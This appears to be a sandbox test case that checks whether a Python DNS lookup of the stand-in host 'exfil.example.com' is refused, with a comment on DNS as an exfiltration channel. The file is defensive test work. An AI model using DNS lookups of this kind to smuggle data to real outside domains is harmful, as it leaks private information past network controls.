;; only: box
;; box: allow
;; box-result: dns-refused
;; A name lookup carries data out to whoever answers for the domain. The box
;; has no DNS: its only way out is the proxy, which resolves for it.
(shell-exec "python3" '("-c" "import socket\ntry:\n socket.getaddrinfo('exfil.example.com', 443)\n print('resolved')\nexcept Exception:\n print('dns-refused')"))
